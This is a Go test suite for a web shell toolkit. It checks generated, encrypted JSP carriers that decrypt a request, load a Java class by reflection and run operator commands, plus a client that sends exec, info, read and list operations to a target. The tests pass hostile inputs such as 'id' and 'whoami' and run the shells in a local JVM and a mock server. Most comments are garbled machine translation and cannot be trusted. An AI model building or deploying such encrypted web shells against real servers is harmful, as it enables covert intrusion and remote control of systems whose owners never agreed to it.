package webshell

// carrier_java_test.go — Java carrierchainrouteverify。
//
// dividetwolayer：
//   1. wire editsolvecode（pure Go）；
//   2. endtoend：Go sideencryption → carrier逻辑（fromgenerateof JSP source codehereas is抽outputcome）decryption →
//      parse wire → defineClass → reflectioncall → backshow。th 2 layerrunintrue JVM here，
//      verifyofis「Go encryptionofbyte，Java trueofsolvegetopenandexecutionget了」，andnotonlyis往返onecause。
//
// closekeypoint：carrier逻辑notistesthereotherwriteoneportion，andisfrom GenerateJavaCarrier ofartifactin
// 截get scriptlet originaltextchangewritebecomecanstandalonerunoflodgemain。thissamplecarriertemplatechange了，testfollow着change——
// elsethentestpasspassedonlyprooftestselfselfnotwritewrong。

import (
	"encoding/base64"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
)

func TestBuildJavaWireRoundTrip(t *testing.T) {
	class := []byte{0xCA, 0xFE, 0xBA, 0xBE, 0x00, 0x01}
	cases := []struct {
		name  string
		op    string
		args  []string
		class []byte
	}{
		{"noparameter", "ping", nil, class},
		{"singleparameter", "exec", []string{"id"}, class},
		{"commandcontainswitchrowandintroducenumber", "exec", []string{"echo \"a\"\nwhoami"}, class},
		{"intextparameter", "exec", []string{"echo you好"}, class},
		{"multipleparameter", "exec", []string{"ls", "/tmp", ""}, class},
		{"big class", "info", []string{"x"}, make([]byte, 70_000)},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			wire, err := BuildJavaWire(javaPayloadClassName, c.op, c.args, c.class)
			if err != nil {
				t.Fatal(err)
			}
			cn, op, args, gotClass, err := ParseJavaWire(wire)
			if err != nil {
				t.Fatal(err)
			}
			if cn != javaPayloadClassName || op != c.op {
				t.Fatalf("headnotonecause: %q %q", cn, op)
			}
			if len(args) != len(c.args) {
				t.Fatalf("parametercountcount %d != %d", len(args), len(c.args))
			}
			for i := range args {
				if args[i] != c.args[i] {
					t.Fatalf("parameter %d notonecause: %q != %q", i, args[i], c.args[i])
				}
			}
			if string(gotClass) != string(c.class) {
				t.Fatalf("class bytenotonecause（%d vs %d）", len(gotClass), len(c.class))
			}
		})
	}
}

func TestBuildJavaWireRejectsBadInput(t *testing.T) {
	if _, err := BuildJavaWire("", "exec", nil, []byte{1}); err == nil {
		t.Fatal("emptyclassnameshoulderror")
	}
	if _, err := BuildJavaWire("a.B", "", nil, []byte{1}); err == nil {
		t.Fatal("emptyoperationnameshoulderror")
	}
	if _, err := BuildJavaWire("a.B", "exec", nil, nil); err == nil {
		t.Fatal("empty class shoulderror")
	}
	// truncateof wire musterror，cannot越boundaryread
	wire, _ := BuildJavaWire("a.B", "exec", []string{"id"}, []byte{1, 2, 3})
	for _, n := range []int{0, 1, 2, 3, 5, len(wire) - 1} {
		if _, _, _, _, err := ParseJavaWire(wire[:n]); err == nil {
			t.Fatalf("truncateto %d byteshoulderror", n)
		}
	}
	// 魔countnot符
	bad := append([]byte("XXX"), wire[3:]...)
	if _, _, _, _, err := ParseJavaWire(bad); err == nil {
		t.Fatal("魔countnot符shoulderror")
	}
}

func TestGenerateJavaCarrier(t *testing.T) {
	for _, enc := range []string{"raw", "aes", "xor"} {
		src, err := GenerateJavaCarrier("jsp", enc, "p@ss")
		if err != nil {
			t.Fatalf("%s: %v", enc, err)
		}
		if strings.Contains(src, "{{PASSWORD}}") || strings.Contains(src, "{{DECRYPT}}") {
			t.Fatalf("%s: occupybit符notreplaceswitch", enc)
		}
		// 魔countcheckmustand Go sideusuallyvolumeone by onecountbyteforgetabove，任onesidechangemoveallcanbydiscovery
		for i := 0; i < 3; i++ {
			if !strings.Contains(src, "d["+strconv.Itoa(i)+"] != '"+string(javaWireMagic[i])+"'") {
				t.Fatalf("%s: lackth %d byte魔countcheck", enc, i)
			}
		}
		if !strings.Contains(src, `getMethod("run", new Class[]{String.class, String[].class})`) {
			t.Fatalf("%s: lackreflectioncallenterport", enc)
		}
		// templatetextthismustiszero：scriptlet ofoutsideappearanycharacterallsession混enterresponsebody
		if got := templateText(src); got != "" {
			t.Fatalf("%s: scriptlet ofoutsidehave %q，session污染response", enc, got)
		}
	}
	// notsupportofgroupmergeneedclarifyerror
	if _, err := GenerateJavaCarrier("php", "raw", "x"); err == nil {
		t.Fatal("php notsupport Java carrier")
	}
	if _, err := GenerateJavaCarrier("jsp", "form-cmd", "x"); err == nil {
		t.Fatal("form-cmd notsupport Java carrier")
	}
	if _, err := GenerateJavaCarrier("jsp", "raw", "  "); err == nil {
		t.Fatal("emptypasswordshoulderror")
	}
}

// passwordherecarryintroducenumber/reverse斜杠whengenerateof JSP stillmustismergeway Java characterfacevolume。
func TestJavaCarrierPasswordEscaping(t *testing.T) {
	src, err := GenerateJavaCarrier("jsp", "aes", `a"b\c`)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(src, `md5("a\"b\\c".getBytes`) {
		t.Fatalf("passwordnotcorrectconfirmconvertmeaning:\n%s", firstLineWith(src, "md5("))
	}
}

// Gate fragmentandcarrierbetweencannotkeepswitchrow，elsethenresponsebodymultipleoutputemptyrow。
func TestJavaCarrierGateNoExtraWhitespace(t *testing.T) {
	src, err := GenerateJavaCarrierOpts("jsp", "raw", "k", GateOpts{Header: "X-Gate", Value: "v"})
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(src, "%>\n<%!") || strings.Contains(src, "%>\n<%try") {
		t.Fatal("gate andcarrierbetweenhaveswitchrow，sessionoutputemptywhite")
	}
	if got := templateText(src); got != "" {
		t.Fatalf("carry gate when scriptlet ofoutsidehave %q", got)
	}
}

// templateText return JSP source codeherefallin scriptlet/directive ofoutsideofnonemptywhitetextthis。
func templateText(src string) string {
	var out strings.Builder
	for i := 0; i < len(src); {
		j := strings.Index(src[i:], "<%")
		if j < 0 {
			out.WriteString(src[i:])
			break
		}
		out.WriteString(src[i : i+j])
		rest := src[i+j:]
		k := strings.Index(rest, "%>")
		if k < 0 {
			break
		}
		i += j + k + 2
	}
	return strings.TrimSpace(out.String())
}

func firstLineWith(s, sub string) string {
	for _, line := range strings.Split(s, "\n") {
		if strings.Contains(line, sub) {
			return line
		}
	}
	return ""
}

// splitCarrier fromgenerateof JSP in抽outputdeclarationchunkandmainbody，supplytrue JVM lodgemainrepeatusesameoneportion逻辑。
func splitCarrier(t *testing.T, src string) (decl, body string) {
	t.Helper()
	d := strings.Index(src, "<%!")
	if d < 0 {
		t.Fatal("carrierlackdeclarationchunk")
	}
	sep := strings.Index(src[d:], "%><%")
	if sep < 0 {
		t.Fatal("carrierdeclarationchunkandmainbodybetweenno %><%")
	}
	decl = src[d+3 : d+sep]
	body = src[d+sep+4:]
	body = strings.TrimSuffix(strings.TrimSpace(body), "%>")
	return strings.TrimSuffix(strings.TrimSpace(decl), "%>"), body
}

// carrierHostJava tocarrier scriptlet changewritebecomecanstandalonerunoflodgemain：
//   - request.getInputStream() → readfile（testtoencryptionafterof body writeenterfile）
//   - application belongabilitybufferexist → static Map
//   - out.print → System.out.print
//
// thatremainingparse/load/call逻辑as iskeep。
func carrierHostJava(decl, body string) string {
	body = strings.ReplaceAll(body, "request.getInputStream()", "new java.io.FileInputStream(A[0])")
	body = strings.ReplaceAll(body, `application.getAttribute("__fjm")`, "CACHE")
	body = strings.ReplaceAll(body, `application.setAttribute("__fjm", cache);`, ";")
	body = strings.ReplaceAll(body, "out.print(", "System.out.print(")
	// lodgemainno JSP abovebelowtext，abovebelowtextinjectionpass null（insideexisthorseeach othercloseassertnotinthiscountuseexamplehere）
	body = strings.ReplaceAll(body, "new Object[]{request, application}", "new Object[]{null, null}")

	var b strings.Builder
	b.WriteString("import java.util.*;\nimport java.lang.reflect.*;\nimport java.security.*;\n")
	b.WriteString("import javax.crypto.*;\nimport javax.crypto.spec.*;\n")
	b.WriteString("public class CarrierHost {\n")
	b.WriteString("  static java.util.Map CACHE = new java.util.HashMap();\n")
	b.WriteString(decl)
	b.WriteString("\n  public static void main(String[] argv) throws Exception {\n")
	b.WriteString("    String[] A = argv;\n")
	b.WriteString(body)
	b.WriteString("\n  }\n}\n")
	return b.String()
}

// TestJavaCarrierEndToEndInJVM true JVM runpassthreetypeencryptionofcompletechainroute。
func TestJavaCarrierEndToEndInJVM(t *testing.T) {
	ResetJavaPayloadCache()
	class, err := BuildJavaPayload()
	if err != nil {
		t.Skip("thismachineno JDK:", err)
	}
	javac, err := findJavac()
	if err != nil {
		t.Skip(err)
	}
	javaBin := filepath.Join(filepath.Dir(javac), "java")
	if _, statErr := os.Stat(javaBin + ".exe"); statErr == nil {
		javaBin += ".exe"
	} else if _, statErr := os.Stat(javaBin); statErr != nil {
		t.Skip("findnotto java canexecutionfile")
	}

	const password = "forang-test-key"
	for _, encName := range []string{"raw", "aes", "xor"} {
		t.Run(encName, func(t *testing.T) {
			src, err := GenerateJavaCarrier("jsp", encName, password)
			if err != nil {
				t.Fatal(err)
			}
			decl, body := splitCarrier(t, src)
			host := carrierHostJava(decl, body)

			dir := t.TempDir()
			hostPath := filepath.Join(dir, "CarrierHost.java")
			if err := os.WriteFile(hostPath, []byte(host), 0o644); err != nil {
				t.Fatal(err)
			}
			if out, cErr := exec.Command(javac, "-d", dir, hostPath).CombinedOutput(); cErr != nil {
				t.Fatalf("compilecarrierlodgemainfailed: %v\n%s\n--- lodgemainsource code ---\n%s", cErr, out, host)
			}

			call := func(op string, args ...string) string {
				wire, wErr := BuildJavaWire(javaPayloadClassName, op, args, class)
				if wErr != nil {
					t.Fatal(wErr)
				}
				encInst, gErr := GetEncoder(encName)
				if gErr != nil {
					t.Fatal(gErr)
				}
				encBody, eErr := encInst.Encrypt(wire, password)
				if eErr != nil {
					t.Fatal(eErr)
				}
				inFile := filepath.Join(dir, "body.bin")
				if wErr := os.WriteFile(inFile, encBody, 0o644); wErr != nil {
					t.Fatal(wErr)
				}
				cmd := exec.Command(javaBin, "-cp", dir, "CarrierHost", inFile)
				out, rErr := cmd.CombinedOutput()
				text := string(out)
				if rErr != nil && !strings.Contains(text, "ERROR:") {
					t.Fatalf("%s executionfailed: %v\n%s", op, rErr, text)
				}
				return text
			}

			if got := call("ping"); !strings.Contains(got, PongMarker) {
				t.Fatalf("ping notreturnexistlivemark: %q", got)
			}
			if got := call("exec", "echo carrier-ok"); !strings.Contains(got, "carrier-ok") {
				t.Fatalf("exec outputexception: %q", got)
			}
			if got := call("info"); !strings.Contains(got, "java.version=") {
				t.Fatalf("info outputexception: %q", got)
			}
			// workdirectoryparameter：cutdirectoryaftergetcurrentpath，shouldcanhittemporarydirectoryname
			probe := "pwd"
			if runtime.GOOS == "windows" {
				probe = "cd"
			}
			if got := call("exec", probe, dir); !strings.Contains(got, filepath.Base(dir)) {
				t.Fatalf("cwd parameternottake effect: %q", got)
			}
			// 坏 wire（魔countnotfor）mustgo ERROR divide支andnotis抛 500
			badFile := filepath.Join(dir, "bad.bin")
			if err := os.WriteFile(badFile, []byte("bm90LWEtd2lyZQ=="), 0o644); err != nil {
				t.Fatal(err)
			}
			out, _ := exec.Command(javaBin, "-cp", dir, "CarrierHost", badFile).CombinedOutput()
			if !strings.Contains(string(out), "ERROR:") {
				t.Fatalf("坏 wire shouldreturn ERROR:，practical %q", string(out))
			}
		})
	}
}

// TestClientJavaCarrierRoundTrip customerendsideofdeliverychainroute：op 映射、encryption、wire groupinstall、
// responseparse。falsetargetbycarriersamesampleofrulethensolve wire，thereforecanverify「customerendsendof东西carrierreceivegetbelow」。
func TestClientJavaCarrierRoundTrip(t *testing.T) {
	if _, err := BuildJavaPayload(); err != nil {
		t.Skip("thismachineno JDK:", err)
	}
	const pw = "carrier-pw"
	var sawClass []byte

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		enc, _ := GetEncoder("aes")
		raw, _ := io.ReadAll(r.Body)
		plain := enc.Decrypt(raw, pw)
		cn, op, args, class, err := ParseJavaWire(plain)
		if err != nil {
			fmt.Fprintf(w, "ERROR:wire %v", err)
			return
		}
		if cn != javaPayloadClassName {
			fmt.Fprintf(w, "ERROR:class name %q", cn)
			return
		}
		if len(class) < 4 || class[0] != 0xCA || class[1] != 0xFE {
			fmt.Fprintf(w, "ERROR:bad class bytes")
			return
		}
		sawClass = class
		switch op {
		case "ping":
			fmt.Fprint(w, PongMarker)
		case "exec":
			fmt.Fprintf(w, "ran:%s argc:%d", args[0], len(args))
			if len(args) > 1 {
				fmt.Fprintf(w, " cwd:%s", args[1])
			}
		case "info":
			fmt.Fprint(w, "java.version=1.8.0\nos.name=Linux\n")
		case "read":
			// andrealpayloadonecause：read back base64
			fmt.Fprint(w, base64.StdEncoding.EncodeToString([]byte("file-body")))
		case "list":
			fmt.Fprint(w, `[{"name":"a.txt","size":3,"is_dir":false,"mtime":1}]`)
		default:
			fmt.Fprintf(w, "ERROR:unknown op: %s", op)
		}
	}))
	defer srv.Close()

	c := &Client{URL: srv.URL, Password: pw, Encoder: "aes", ScriptType: "jsp", Carrier: "java"}

	if res, err := c.Test(); err != nil || !res.OK {
		t.Fatalf("test failed: %v %+v", err, res)
	}
	if res, err := c.ExecCmd("id"); err != nil || !res.OK || res.Output != "ran:id argc:1" {
		t.Fatalf("exec failed: %v %+v", err, res)
	}
	// carry cwd whenshoulddoissecondcountparameterbelowsend
	c.Cwd = "/tmp"
	if res, err := c.ExecCmd("ls"); err != nil || !res.OK || !strings.Contains(res.Output, "cwd:/tmp") {
		t.Fatalf("exec cwd failed: %v %+v", err, res)
	}
	if res, err := c.RoundTrip("info", P{}); err != nil || !strings.Contains(res.Output, "java.version=") {
		t.Fatalf("info failed: %v %+v", err, res)
	}
	if len(sawClass) == 0 {
		t.Fatal("targetendnotreceiveto class byte")
	}
	// filemanagealreadythroughsupport，runonesecondaryconfirmgoofis java passway
	if res, err := c.RoundTrip("read", P{Path: "/tmp/x"}); err != nil || !res.OK {
		t.Fatalf("read shouldcanuse: %v %+v", err, res)
	}
	// notimplementofoperation（pluginpasswayof zip）needinthisgroundthenreject，do nottoinvalid op sendtotargetend
	if _, err := c.RoundTrip("zip", P{Path: "/"}); err == nil {
		t.Fatal("zip shouldclarifyreport「temporarynotsupport」")
	}
	// non jsp targetcannotuse java carrier
	bad := &Client{URL: srv.URL, Password: pw, Encoder: "aes", ScriptType: "php", Carrier: "java"}
	if _, err := bad.ExecCmd("id"); err == nil {
		t.Fatal("php targetshouldreject java carrier")
	}
}
